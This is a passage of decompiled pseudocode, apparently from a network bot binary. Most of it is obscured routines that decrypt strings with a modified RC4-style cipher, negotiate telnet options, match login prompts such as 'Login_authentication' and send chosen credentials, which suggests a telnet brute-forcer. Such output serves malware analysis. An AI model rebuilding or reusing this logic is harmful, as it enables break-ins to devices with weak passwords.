                              pbVar91 = pbVar91 + 1;
                              uVar79 = uVar64;
                            } while (uVar86 != 0);
                            uVar79 = *puVar56;
                          }
                          *(undefined1 *)((int)puVar23 + 0x18e) = 0;
                        }
                        pbVar91 = (byte *)puVar23[0x62];
                        uVar86 = FUN_000621e4(pbVar91);
                        if (uVar86 <= uVar79) {
                          uVar88 = 0;
                          iVar27 = iVar25;
                          do {
                            uVar64 = 0;
                            if (uVar86 != 0) {
                              while( true ) {
                                puVar81 = (uint *)(uint)pbVar91[uVar64];
                                if (puVar81 != (uint *)0x3f) {
                                  local_19a4 = (uint *)(uint)*(byte *)(iVar27 + uVar64);
                                }
                                if (puVar81 != (uint *)0x3f && local_19a4 != puVar81) break;
                                uVar64 = uVar64 + 1;
                                if (uVar86 == uVar64) goto LAB_0004e55c;
                              }
                            }
                            if (uVar64 == uVar86) {
LAB_0004e55c:
                              iVar27 = uVar88 + uVar86;
                              goto LAB_0004e560;
                            }
                            uVar88 = uVar88 + 1;
                            iVar27 = iVar27 + 1;
                          } while (uVar88 <= uVar79 - uVar86);
                        }
                        iVar27 = -1;
LAB_0004e560:
                        FUN_00039b20(local_1278);
                        uVar79 = (uint)*(ushort *)(puVar23 + 99);
                        FUN_00036ff0(&local_278,local_1278,0x100);
                        if (uVar79 != 0) {
                          iVar28 = 0;
                          uVar88 = 0;
                          iVar29 = 0;
                          uVar86 = 1;
                          do {
                            iVar28 = (iVar28 + 1) % 0x100;
                            bVar42 = *(byte *)((int)&local_278 + iVar28);
                            uVar88 = bVar42 + uVar88;
                            sVar1 = (short)iVar28 + ((ushort)uVar88 & 0xff);
                            iVar30 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                   0xff) & 0xff00));
                            bVar62 = *(byte *)((int)&local_278 + iVar30);
                            *(undefined1 *)((int)&local_278 + iVar28) =
                                 *(undefined1 *)((int)&local_278 + (uVar88 & 0xff));
                            iVar29 = (uint)bVar62 + iVar29;
                            *(byte *)((int)&local_278 + (uVar88 & 0xff)) = bVar42;
                            uVar64 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                            if (-1 < (int)uVar86) {
                              uVar64 = uVar86 >> 0x1f | uVar86 << 1;
                            }
                            uVar79 = uVar79 - 1;
                            uVar75 = *(byte *)((int)&local_278 +
                                              ((uint)*(byte *)((int)&local_278 +
                                                              (iVar29 + uVar88 & 0xff)) +
                                               (uint)*(byte *)((int)&local_278 + iVar30) & 0xff)) ^
                                     uVar64;
                            uVar86 = uVar75 & 0xff;
                            local_19a4 = (uint *)((uint)*pbVar91 ^ uVar86 >> 4);
                            *pbVar91 = (byte)local_19a4 ^
                                       ((byte)(uVar75 << 3) | (byte)(uVar86 >> 5));
                            pbVar91 = pbVar91 + 1;
                            uVar86 = uVar64;
                          } while (uVar79 != 0);
                        }
                        *(undefined1 *)((int)puVar23 + 0x18e) = 1;
                        puVar81 = local_19a4;
                        if (iVar27 == -1) {
                          uVar79 = *puVar56;
                          if (0 < (int)uVar79) {
                            local_19a4 = (uint *)0x0;
                            puVar81 = puVar55;
                            do {
                              while( true ) {
                                if ((char)*puVar81 != -1) goto LAB_0004e7c8;
                                pcVar36 = (char *)((int)puVar55 + uVar79);
                                pcVar57 = (char *)((int)puVar81 + 1);
                                if (pcVar36 <= pcVar57) goto LAB_0004e7c8;
                                cVar61 = *pcVar57;
                                if (cVar61 != -3) break;
                                if (((char *)((int)puVar81 + 2) < pcVar36) &&
                                   (*(char *)((int)puVar81 + 2) == '\x1f')) {
                                  local_278 = CONCAT53(local_278._3_5_,0x1f0000);
                                  local_278 = CONCAT62(local_278._2_6_,0xfbff);
                                  cStack_1270 = -0x10;
                                  local_1278[0] = (char)uVar12;
                                  local_1278[1] = (char)((ulonglong)uVar12 >> 8);
                                  local_1278._2_2_ = (undefined2)((ulonglong)uVar12 >> 0x10);
                                  uStack_1274 = (uint)((ulonglong)uVar12 >> 0x20);
                                  FUN_0005dc50(*puVar43,&local_278,3);
                                  uVar79 = *puVar43;
                                  uVar58 = 9;
                                  puVar77 = (uint *)local_1278;
                                }
                                else {
LAB_0004e754:
                                  pcVar59 = (char *)((int)puVar81 + 2);
                                  if (pcVar36 <= pcVar59) goto LAB_0004e7c8;
                                  if (cVar61 == -5) {
                                    cVar61 = -3;
LAB_0004e77c:
                                    *pcVar57 = cVar61;
                                  }
                                  else if (cVar61 == -3) {
                                    cVar61 = -4;
                                    goto LAB_0004e77c;
                                  }
                                  if (*pcVar59 == -5) {
                                    cVar61 = -3;
LAB_0004e7a0:
                                    *pcVar59 = cVar61;
                                  }
                                  else if (*pcVar59 == -3) {
                                    cVar61 = -4;
                                    goto LAB_0004e7a0;
                                  }
                                  uVar79 = *puVar43;
                                  uVar58 = 3;
                                  puVar77 = puVar81;
                                }
                                FUN_0005dc50(uVar79,puVar77,uVar58);
                                local_19a4 = (uint *)((int)local_19a4 + 3);
                                puVar81 = (uint *)((int)puVar81 + 3);
                                uVar79 = *puVar56;
                                if ((int)uVar79 <= (int)local_19a4) goto LAB_0004e7c8;
                              }
                              if (cVar61 != -1) goto LAB_0004e754;
                              local_19a4 = (uint *)((int)local_19a4 + 2);
                              puVar81 = (uint *)((int)puVar81 + 2);
                              uVar79 = *puVar56;
                            } while ((int)local_19a4 < (int)uVar79);
LAB_0004e7c8:
                            puVar77 = local_19a4;
                            if ((int)local_19a4 < 1) goto LAB_0004bf50;
                            uVar79 = 3;
                            goto LAB_0004f708;
                          }
                          goto LAB_00050fc8;
                        }
                        FUN_0005dc50(*puVar43,&DAT_00014f44,0x12);
                        uVar86 = 0xc;
                        *puVar69 = 0xc;
                        goto LAB_00050fd8;
                      case 3:
                        if (*(char *)((int)DAT_0008723c + 0x166) != '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x58];
                          uVar79 = (uint)*(ushort *)(puVar23 + 0x59);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar79 != 0) {
                            iVar27 = 0;
                            bVar42 = 0;
                            cVar61 = '\0';
                            uVar86 = 1;
                            do {
                              uVar88 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                              iVar27 = (iVar27 + 1) % 0x100;
                              cVar3 = *(char *)((int)&local_278 + iVar27);
                              bVar42 = cVar3 + bVar42;
                              sVar1 = (short)iVar27 + (ushort)bVar42;
                              iVar28 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar2 = *(char *)((int)&local_278 + iVar28);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uint)bVar42);
                              cVar61 = cVar2 + cVar61;
                              *(char *)((int)&local_278 + (uint)bVar42) = cVar3;
                              if (-1 < (int)uVar86) {
                                uVar88 = uVar86 >> 0x1f | uVar86 << 1;
                              }
                              uVar79 = uVar79 - 1;
                              uVar64 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (uint)(byte)(cVar61 + bVar42)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar28) & 0xff))
                                       ^ uVar88;
                              uVar86 = uVar64 & 0xff;
                              local_19a4 = (uint *)((uint)*pbVar91 ^ uVar86 >> 4);
                              *pbVar91 = (byte)local_19a4 ^
                                         ((byte)(uVar64 << 3) | (byte)(uVar86 >> 5));
                              pbVar91 = pbVar91 + 1;
                              uVar86 = uVar88;
                            } while (uVar79 != 0);
                          }
                          *(undefined1 *)((int)puVar23 + 0x166) = 0;
                          puVar81 = local_19a4;
                        }
                        uVar97 = FUN_0005211c(puVar23[0x58],&DAT_00014e9b);
                        puVar23 = DAT_0008723c;
                        local_19a4 = (uint *)((ulonglong)uVar97 >> 0x20);
                        piVar80 = (int *)uVar97;
                        if (*(char *)((int)DAT_0008723c + 0x166) == '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x58];
                          uVar79 = (uint)*(ushort *)(puVar23 + 0x59);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          local_19a4 = extraout_r1_03;
                          if (uVar79 != 0) {
                            iVar27 = 0;
                            local_19a4 = (uint *)0x0;
                            iVar28 = 0;
                            uVar86 = 1;
                            do {
                              iVar27 = (iVar27 + 1) % 0x100;
                              bVar42 = *(byte *)((int)&local_278 + iVar27);
                              local_19a4 = (uint *)((uint)bVar42 + (int)local_19a4);
                              sVar1 = (short)iVar27 + ((ushort)local_19a4 & 0xff);
                              iVar29 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              bVar62 = *(byte *)((int)&local_278 + iVar29);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + ((uint)local_19a4 & 0xff));
                              iVar28 = (uint)bVar62 + iVar28;
                              *(byte *)((int)&local_278 + ((uint)local_19a4 & 0xff)) = bVar42;
                              uVar88 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                              if (-1 < (int)uVar86) {
                                uVar88 = uVar86 >> 0x1f | uVar86 << 1;
                              }
                              uVar79 = uVar79 - 1;
                              uVar64 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (iVar28 + (int)local_19a4 & 0xffU))
                                                 + (uint)*(byte *)((int)&local_278 + iVar29) & 0xff)
                                                ) ^ uVar88;
                              uVar86 = uVar64 & 0xff;
                              puVar81 = (uint *)((uint)*pbVar91 ^ uVar86 >> 4);
                              *pbVar91 = (byte)puVar81 ^ ((byte)(uVar64 << 3) | (byte)(uVar86 >> 5))
                              ;
                              pbVar91 = pbVar91 + 1;
                              uVar86 = uVar88;
                            } while (uVar79 != 0);
                          }
                          *(undefined1 *)((int)puVar23 + 0x166) = 1;
                        }
                        puVar90 = (uint *)*puVar56;
                        puVar77 = puVar90;
LAB_0004cd90:
                        do {
                          puVar35 = puVar77;
                          if ((int)puVar35 < 2) {
                            if (piVar80 != (int *)0x0) {
                              iVar27 = piVar80[1];
                              if (iVar27 < 1) {
                                local_19a4 = (uint *)0x0;
                              }
                              else {
                                iVar29 = *piVar80;
                                iVar28 = 0;
                                piVar78 = piVar80;
                                do {
                                  iVar30 = *(int *)(iVar29 + iVar28 * 4);
                                  local_19a4 = (uint *)FUN_000621e4(iVar30);
                                  if (local_19a4 <= puVar90) {
                                    uVar79 = 0;
                                    iVar31 = iVar25;
                                    do {
                                      puVar81 = (uint *)0x0;
                                      if (local_19a4 != (uint *)0x0) {
                                        while( true ) {
                                          piVar85 = (int *)(uint)*(byte *)(iVar30 + (int)puVar81);
                                          if (piVar85 != (int *)0x3f) {
                                            piVar78 = (int *)(uint)*(byte *)(iVar31 + (int)puVar81);
                                          }
                                          if (piVar85 != (int *)0x3f && piVar78 != piVar85) break;
                                          puVar81 = (uint *)((int)puVar81 + 1);
                                          if (local_19a4 == puVar81) goto LAB_0004fdf4;
                                        }
                                      }
                                      if (puVar81 == local_19a4) {
LAB_0004fdf4:
                                        local_19a4 = (uint *)(uVar79 + (int)local_19a4);
                                        if (local_19a4 != (uint *)0xffffffff) goto LAB_000505f8;
                                        break;
                                      }
                                      uVar79 = uVar79 + 1;
                                      iVar31 = iVar31 + 1;
                                    } while (uVar79 <= (uint)((int)puVar90 - (int)local_19a4));
                                  }
                                  iVar28 = iVar28 + 1;
                                } while (iVar28 != iVar27);
                                local_19a4 = (uint *)0x0;
LAB_000505f8:
                                if (0 < iVar27) {
                                  iVar28 = 0;
                                  do {
                                    if (*(int *)(*piVar80 + iVar28 * 4) != 0) {
                                      thunk_FUN_0005b784();
                                      iVar27 = piVar80[1];
                                      *(undefined4 *)(*piVar80 + iVar28 * 4) = 0;
                                    }
                                    iVar28 = iVar28 + 1;
                                  } while (iVar28 < iVar27);
                                }
                              }
                              if (*piVar80 != 0) {
                                thunk_FUN_0005b784();
                              }
                              thunk_FUN_0005b784(piVar80);
                              puVar77 = local_19a4;
                              if (0 < (int)local_19a4) goto LAB_0004d620;
                              goto LAB_0004bf50;
                            }
                            goto LAB_00050fc8;
                          }
                          uVar79 = *(byte *)(iVar21 + (int)puVar35) - 0x23;
                          if (uVar79 < 0x1c) {
                            puVar81 = puVar35;
                            if ((1 << (uVar79 & 0xff) & 0x8800007U) == 0) {
                              puVar81 = local_19a4;
                            }
                            local_19a4 = puVar81;
                            puVar77 = (uint *)((int)puVar35 + -1);
                            puVar81 = local_19a4;
                            if (uVar79 < 0x1c) goto LAB_0004cdc8;
                            goto LAB_0004cd90;
                          }
                          puVar77 = (uint *)((int)puVar35 + -1);
                          puVar81 = local_19a4;
                          if (0x1b < uVar79) goto LAB_0004cd90;
LAB_0004cdc8:
                          puVar77 = (uint *)((int)puVar35 + -1);
                          puVar81 = local_19a4;
                        } while ((1 << (uVar79 & 0xff) & 0x8800007U) == 0);
                        puVar77 = local_19a4;
                        if ((int)local_19a4 < 1) goto LAB_0004bf50;
LAB_0004d620:
                        uVar79 = *puVar49;
                        if (uVar79 == 0) {
                          uVar79 = thunk_FUN_0005c234(0x19c);
                          *puVar49 = uVar79;
                          if (uVar79 != 0) {
                            iVar27 = 0;
                            FUN_00061b28(uVar79,0,0x19c);
                            do {
                              if ((&DAT_00016500)[iVar27 * 0x19c] != '\0') {
                                pcVar57 = (&PTR_s_Login_authentication_00016504)[iVar27 * 0x67];
                                cVar61 = *pcVar57;
                                if (cVar61 == '\0') {
                                  uVar79 = 0;
                                }
                                else {
                                  iVar28 = 0;
                                  iVar29 = 1;
                                  pcVar36 = pcVar57;
                                  uVar86 = 1;
                                  uVar88 = 0;
                                  do {
                                    uVar79 = uVar86;
                                    switch(cVar61) {
                                    case '$':
                                      uVar17 = 3;
                                      goto LAB_0004d950;
                                    default:
                                      (&DAT_00086e80)[uVar88 * 8] = 7;
                                      *(char *)(uVar88 * 8 + 0x86e84) = cVar61;
                                      break;
                                    case '*':
                                      (&DAT_00086e80)[uVar88 * 8] = 5;
                                      break;
                                    case '+':
                                      (&DAT_00086e80)[uVar88 * 8] = 6;
                                      break;
                                    case '.':
                                      uVar17 = 1;
                                      goto LAB_0004d950;
                                    case '?':
                                      uVar17 = 4;
                                      goto LAB_0004d950;
                                    case '[':
                                      if (pcVar57[iVar28 + 1] == '^') {
                                        (&DAT_00086e80)[uVar88 * 8] = 9;
                                        iVar28 = iVar28 + 1;
                                        if (pcVar36[2] == '\0') goto LAB_0004d66c;
                                      }
                                      else {
                                        (&DAT_00086e80)[uVar88 * 8] = 8;
                                      }
                                      cVar61 = pcVar57[iVar28 + 1];
                                      iVar30 = iVar29;
                                      iVar31 = iVar28 + 1;
                                      if (cVar61 == '\\') goto LAB_0004d9d4;
                                      while (iVar28 = iVar31, cVar61 != '\0' && cVar61 != ']') {
                                        if (0x27 < iVar30) goto LAB_0004d66c;
                                        while( true ) {
                                          (&DAT_00087380)[iVar30] = cVar61;
                                          iVar30 = iVar30 + 1;
                                          cVar61 = pcVar57[iVar28 + 1];
                                          iVar31 = iVar28 + 1;
                                          if (cVar61 != '\\') break;
LAB_0004d9d4:
                                          if ((0x26 < iVar30) ||
                                             (iVar28 = iVar28 + 2, pcVar57[iVar28] == '\0'))
                                          goto LAB_0004d66c;
                                          (&DAT_00087380)[iVar30] = 0x5c;
                                          iVar30 = iVar30 + 1;
                                          cVar61 = pcVar57[iVar28];
                                        }
                                      }
                                      if (0x27 < iVar30) goto LAB_0004d66c;
                                      (&DAT_00087380)[iVar30] = 0;
                                      *(undefined **)(uVar88 * 8 + 0x86e84) = &DAT_00087380 + iVar29
                                      ;
                                      iVar29 = iVar30 + 1;
                                      break;
                                    case '\\':
                                      iVar30 = iVar28 + 1;
                                      switch(pcVar57[iVar30]) {
                                      case 'D':
                                        (&DAT_00086e80)[uVar88 * 8] = 0xb;
                                        iVar28 = iVar30;
                                        break;
                                      case 'E':
                                      case 'F':
                                      case 'G':
                                      case 'H':
                                      case 'I':
                                      case 'J':
                                      case 'K':
                                      case 'L':
                                      case 'M':
                                      case 'N':
                                      case 'O':
                                      case 'P':
                                      case 'Q':
                                      case 'R':
                                      case 'T':
                                      case 'U':
                                      case 'V':
                                      case 'X':
                                      case 'Y':
                                      case 'Z':
                                      case '[':
                                      case '\\':
                                      case ']':
                                      case '^':
                                      case '_':
                                      case '`':
                                      case 'a':
                                      case 'b':
                                      case 'c':
                                      case 'e':
                                      case 'f':
                                      case 'g':
                                      case 'h':
                                      case 'i':
                                      case 'j':
                                      case 'k':
                                      case 'l':
                                      case 'm':
                                      case 'n':
                                      case 'o':
                                      case 'p':
                                      case 'q':
                                      case 'r':
                                      case 't':
                                      case 'u':
                                      case 'v':
switchD_0004d848_caseD_45:
                                        (&DAT_00086e80)[uVar88 * 8] = 7;
                                        *(char *)(uVar88 * 8 + 0x86e84) = pcVar57[iVar30];
                                        iVar28 = iVar30;
                                        break;
                                      case 'S':
                                        (&DAT_00086e80)[uVar88 * 8] = 0xf;
                                        iVar28 = iVar30;
                                        break;
                                      case 'W':
                                        (&DAT_00086e80)[uVar88 * 8] = 0xd;
                                        iVar28 = iVar30;
                                        break;
                                      case 'd':
                                        (&DAT_00086e80)[uVar88 * 8] = 10;
                                        iVar28 = iVar30;
                                        break;
                                      case 's':
                                        (&DAT_00086e80)[uVar88 * 8] = 0xe;
                                        iVar28 = iVar30;
                                        break;
                                      case 'w':
                                        (&DAT_00086e80)[uVar88 * 8] = 0xc;
                                        iVar28 = iVar30;
                                        break;
                                      default:
                                        if (pcVar57[iVar30] != '\0') goto switchD_0004d848_caseD_45;
                                      }
                                      break;
                                    case '^':
                                      uVar17 = 2;
LAB_0004d950:
                                      (&DAT_00086e80)[uVar88 * 8] = uVar17;
                                    }
                                    if (pcVar57[iVar28] == '\0') goto LAB_0004d66c;
                                    iVar28 = iVar28 + 1;
                                    pcVar36 = pcVar57 + iVar28;
                                    cVar61 = *pcVar36;
                                  } while ((cVar61 != '\0') &&
                                          (uVar86 = uVar79 + 1, uVar88 = uVar79, uVar79 < 0x1d));
                                }
                                (&DAT_00086e80)[uVar79 * 8] = 0;
                                local_1278[0] = '\0';
                                local_1278[1] = '\0';
                                local_1278._2_2_ = 0;
                                if (DAT_00086e80 != '\x02') {
                                  iVar28 = 0;
                                  do {
                                    pcVar57 = (char *)(iVar25 + iVar28);
                                    iVar29 = FUN_0005a424(&DAT_00086e80,pcVar57,local_1278);
                                    if (iVar29 != 0) {
                                      if (*pcVar57 != '\0') goto joined_r0x0004dbc4;
                                      break;
                                    }
                                    iVar28 = iVar28 + 1;
                                  } while (*pcVar57 != '\0');
                                  goto LAB_0004d66c;
                                }
                                iVar28 = FUN_0005a424(&DAT_00086e88,puVar55,local_1278);
                                iVar28 = iVar28 + -1;
joined_r0x0004dbc4:
                                if (iVar28 == -1) goto LAB_0004d66c;
                                FUN_00036ff0(*puVar49,&DAT_00016500 + iVar27 * 0x19c,0x19c);
                                uVar79 = *puVar49;
                                uVar88 = (uint)*(byte *)(uVar79 + 0x198);
                                uVar86 = 0x28;
                                if (uVar88 < 0x28) {
                                  uVar86 = uVar88;
                                }
                                if (uVar88 < uVar86 + 10) {
                                  local_19ac = (uint *)DAT_000872c8;
                                  uVar64 = DAT_000872c4;
                                  uVar75 = DAT_000872b8;
                                  uVar87 = DAT_000872c0;
                                  uVar89 = DAT_000872d0;
                                  uVar93 = DAT_000872bc;
                                  uVar74 = DAT_000872d4;
                                  uVar94 = DAT_000872cc;
                                  do {
                                    uVar60 = uVar87 ^ uVar89;
                                    uVar40 = uVar64 ^ uVar74;
                                    uVar66 = uVar40 ^ uVar93;
                                    uVar70 = uVar60 << 0xd | uVar40 >> 0x13;
                                    uVar40 = uVar40 << 0xd | uVar60 >> 0x13;
                                    uVar60 = uVar60 ^ uVar75;
                                    iVar27 = uVar70 + uVar66 + (uint)CARRY4(uVar40,uVar60);
                                    lVar5 = (ulonglong)(uVar89 + uVar75) * 0xaaaaaaab;
                                    uVar89 = (uVar74 + uVar93 + (uint)CARRY4(uVar89,uVar75)) *
                                             -0x55555555 +
                                             (uVar89 + uVar75) * -0x55555556 +
                                             (int)((ulonglong)lVar5 >> 0x20);
                                    if (uVar89 < 0x55555556 &&
                                        (uint)(0x55555555 < (uint)lVar5) <= uVar89 + 0xaaaaaaab) {
                                      FUN_00037550(uVar40 + uVar60,iVar27,0x2cf0,0);
                                      uVar41 = extraout_r2_01 & 0x3ff8;
                                      puVar23 = (undefined4 *)&DAT_0002349c;
                                    }
                                    else {
                                      FUN_00037550(uVar40 + uVar60,iVar27,0x4e0,0);
                                      uVar41 = extraout_r2_02 & 0x7f8;
                                      puVar23 = &DAT_00016020;
                                    }
                                    uVar84 = uVar94 ^ uVar93 ^ uVar64;
                                    uVar39 = (uint)local_19ac ^ uVar75 ^ uVar87;
                                    uVar64 = uVar94 ^ uVar93 ^ (uVar64 << 0x11 | uVar87 >> 0xf) ^
                                             uVar66;
                                    uVar94 = uVar64 ^ (uVar84 << 0x11 | uVar39 >> 0xf);
                                    uVar70 = uVar84 ^ uVar70;
                                    uVar93 = uVar70 ^ uVar66;
                                    uVar40 = uVar39 ^ uVar40;
                                    uVar89 = uVar70 << 0xd | uVar40 >> 0x13;
                                    uVar74 = uVar40 << 0xd | uVar70 >> 0x13;
                                    uVar87 = (uint)local_19ac ^ uVar75 ^ uVar87 << 0x11 ^ uVar60;
                                    uVar75 = uVar40 ^ uVar60;
                                    local_19ac = (uint *)(uVar87 ^ uVar39 << 0x11);
                                    uVar87 = uVar87 ^ uVar39;
                                    uVar64 = uVar64 ^ uVar84;
                                    iVar27 = uVar79 + uVar88 * 8;
                                    uVar58 = ((undefined4 *)((int)puVar23 + uVar41))[1];
                                    uVar88 = uVar88 + 1;
                                    *(undefined4 *)(iVar27 + 8) =
                                         *(undefined4 *)((int)puVar23 + uVar41);
                                    *(undefined4 *)(iVar27 + 0xc) = uVar58;
                                  } while ((uVar86 + 10 & 0xff) != uVar88);
                                  *(char *)(uVar79 + 0x198) = (char)uVar88;
                                  DAT_000872b8 = uVar75;
                                  DAT_000872bc = uVar93;
                                  DAT_000872c0 = uVar87;
                                  DAT_000872c4 = uVar64;
                                  DAT_000872c8 = (uint)local_19ac;
                                  DAT_000872cc = uVar94;
                                  DAT_000872d0 = uVar89;
                                  DAT_000872d4 = uVar74;
                                }
                                if (100 < (uVar88 & 0xff)) {
                                  *(undefined1 *)(uVar79 + 0x198) = 100;
                                }
                                goto LAB_000508cc;
                              }
                              uVar79 = *puVar56;
                              puVar82 = (&PTR_s_Login_authentication_00016504)[iVar27 * 0x67];
                              uVar86 = FUN_000621e4(puVar82);
                              if (uVar86 <= uVar79) {
                                uVar64 = uVar79 - uVar86;
                                uVar88 = 0;
                                iVar28 = iVar25;
                                do {
                                  uVar75 = 0;
                                  if (uVar86 != 0) {
                                    while( true ) {
                                      uVar87 = (uint)(byte)puVar82[uVar75];
                                      if (uVar87 != 0x3f) {
                                        uVar79 = (uint)*(byte *)(iVar28 + uVar75);
                                      }
                                      if (uVar87 != 0x3f && uVar79 != uVar87) break;
                                      uVar75 = uVar75 + 1;
                                      if (uVar86 == uVar75) goto LAB_0004d660;
                                    }
                                  }
                                  if (uVar75 == uVar86) {
LAB_0004d660:
                                    iVar28 = uVar88 + uVar86;
                                    goto joined_r0x0004dbc4;
                                  }
                                  uVar88 = uVar88 + 1;
                                  iVar28 = iVar28 + 1;
                                } while (uVar88 <= uVar64);
                              }
LAB_0004d66c:
                              iVar27 = iVar27 + 1;
                            } while (iVar27 != 0x81);
                            iVar27 = 0;
                            FUN_00061b28(*puVar49,0,0x19c);
                            uVar79 = *puVar49;
                            *(undefined4 *)(uVar79 + 8) = uVar13;
                            *(undefined4 *)(uVar79 + 0xc) = uVar14;
                            *(undefined1 *)(uVar79 + 0x198) = 0;
                            *(undefined4 *)(uVar79 + 4) = 0;
                            uVar86 = DAT_000872b8;
                            uVar79 = *puVar49;
                            *(undefined4 *)(uVar79 + 0x10) = uVar15;
                            *(undefined **)(uVar79 + 0x14) = puVar16;
                            local_19b0 = DAT_000872c8;
                            uVar79 = *puVar49;
                            local_19ac = (uint *)DAT_000872cc;
                            uVar88 = DAT_000872c4;
                            uVar64 = DAT_000872bc;
                            uVar75 = DAT_000872c0;
                            uVar87 = DAT_000872d0;
                            uVar89 = DAT_000872d4;
                            do {
                              uVar93 = uVar88 ^ uVar89;
                              uVar74 = uVar75 ^ uVar87;
                              uVar94 = uVar93 ^ uVar64;
                              uVar40 = uVar74 << 0xd | uVar93 >> 0x13;
                              uVar93 = uVar93 << 0xd | uVar74 >> 0x13;
                              uVar74 = uVar74 ^ uVar86;
                              iVar28 = uVar40 + uVar94 + (uint)CARRY4(uVar93,uVar74);
                              lVar5 = (ulonglong)(uVar87 + uVar86) * 0xaaaaaaab;
                              uVar87 = (uVar89 + uVar64 + (uint)CARRY4(uVar87,uVar86)) * -0x55555555
                                       + (uVar87 + uVar86) * -0x55555556 +
                                         (int)((ulonglong)lVar5 >> 0x20);
                              if (uVar87 < 0x55555556 &&
                                  (uint)(0x55555555 < (uint)lVar5) <= uVar87 + 0xaaaaaaab) {
                                FUN_00037550(uVar93 + uVar74,iVar28,0x2cf0,0);
                                uVar60 = extraout_r2_04 & 0x3ff8;
                                puVar23 = (undefined4 *)&DAT_0002349c;
                              }
                              else {
                                FUN_00037550(uVar93 + uVar74,iVar28,0x4e0,0);
                                uVar60 = extraout_r2_03 & 0x7f8;
                                puVar23 = &DAT_00016020;
                              }
                              uVar70 = (uint)local_19ac ^ uVar64 ^ uVar88;
                              uVar66 = local_19b0 ^ uVar86 ^ uVar75;
                              uVar88 = (uint)local_19ac ^ uVar64 ^ (uVar88 << 0x11 | uVar75 >> 0xf)
                                       ^ uVar94;
                              local_19ac = (uint *)(uVar88 ^ (uVar70 << 0x11 | uVar66 >> 0xf));
                              uVar40 = uVar70 ^ uVar40;
                              uVar64 = uVar40 ^ uVar94;
                              uVar93 = uVar66 ^ uVar93;
                              uVar89 = uVar93 << 0xd | uVar40 >> 0x13;
                              uVar87 = uVar40 << 0xd | uVar93 >> 0x13;
                              uVar75 = local_19b0 ^ uVar86 ^ uVar75 << 0x11 ^ uVar74;
                              uVar86 = uVar93 ^ uVar74;
                              local_19b0 = uVar75 ^ uVar66 << 0x11;
                              uVar75 = uVar75 ^ uVar66;
                              uVar88 = uVar88 ^ uVar70;
                              iVar28 = uVar79 + iVar27 * 8;
                              iVar27 = iVar27 + 1;
                              uVar58 = ((undefined4 *)((int)puVar23 + uVar60))[1];
                              *(undefined4 *)(iVar28 + 0x18) =
                                   *(undefined4 *)((int)puVar23 + uVar60);
                              *(undefined4 *)(iVar28 + 0x1c) = uVar58;
                            } while (iVar27 != 0x12);
                            *(undefined1 *)(uVar79 + 0x198) = 0x14;
                            DAT_000872b8 = uVar86;
                            DAT_000872bc = uVar64;
                            DAT_000872c0 = uVar75;
                            DAT_000872c4 = uVar88;
                            DAT_000872c8 = local_19b0;
                            DAT_000872cc = (uint)local_19ac;
                            DAT_000872d0 = uVar87;
                            DAT_000872d4 = uVar89;
                            goto LAB_000508cc;
                          }
                          if (-1 < (int)*puVar43) {
                            FUN_00063784();
                          }
                          if (*puVar48 != 0) {
                            thunk_FUN_0005b784();
                            *puVar48 = 0;
                            *puVar47 = 0;
                            *puVar46 = 0;
                          }
                          if (*puVar49 != 0) {
                            thunk_FUN_0005b784();
                            *puVar49 = 0;
                            *(byte *)puVar45 = 0;
                          }
                          *puVar43 = 0xffffffff;
                          goto LAB_00050598;
                        }
LAB_000508cc:
                        uVar86 = *puVar43;
                        puVar23 = (undefined4 *)(uVar79 + (uint)(byte)*puVar45 * 8 + 8);
                        uVar73 = *puVar23;
                        *puVar51 = (uint)puVar23;
                        uVar58 = FUN_000621e4(uVar73);
                        FUN_0005dc50(uVar86,uVar73,uVar58);
                        FUN_0005dc50(*puVar43,"\r\n",2);
                        uVar79 = 4;
                        goto LAB_00050920;
                      case 4:
                        if (*(char *)((int)DAT_0008723c + 0x16e) != '\0') {
                          FUN_00039b20(local_1278);
                          pbVar91 = (byte *)puVar23[0x5a];
                          uVar79 = (uint)*(ushort *)(puVar23 + 0x5b);
                          FUN_00036ff0(&local_278,local_1278,0x100);
                          if (uVar79 != 0) {
                            iVar27 = 0;
                            bVar42 = 0;
                            cVar61 = '\0';
                            uVar86 = 1;
                            do {
                              uVar88 = (uVar86 >> 0x1f | uVar86 << 1) ^ 0xd800a4;
                              iVar27 = (iVar27 + 1) % 0x100;
                              cVar3 = *(char *)((int)&local_278 + iVar27);
                              bVar42 = cVar3 + bVar42;
                              sVar1 = (short)iVar27 + (ushort)bVar42;
                              iVar28 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 &
                                                                     0xff) & 0xff00));
                              cVar2 = *(char *)((int)&local_278 + iVar28);
                              *(undefined1 *)((int)&local_278 + iVar27) =
                                   *(undefined1 *)((int)&local_278 + (uint)bVar42);
                              cVar61 = cVar2 + cVar61;
                              *(char *)((int)&local_278 + (uint)bVar42) = cVar3;
                              if (-1 < (int)uVar86) {
                                uVar88 = uVar86 >> 0x1f | uVar86 << 1;
                              }
                              uVar79 = uVar79 - 1;
                              uVar64 = *(byte *)((int)&local_278 +
                                                ((uint)*(byte *)((int)&local_278 +
                                                                (uint)(byte)(cVar61 + bVar42)) +
                                                 (uint)*(byte *)((int)&local_278 + iVar28) & 0xff))
                                       ^ uVar88;
                              uVar86 = uVar64 & 0xff;
                              local_19a4 = (uint *)((uint)*pbVar91 ^ uVar86 >> 4);
                              *pbVar91 = (byte)local_19a4 ^
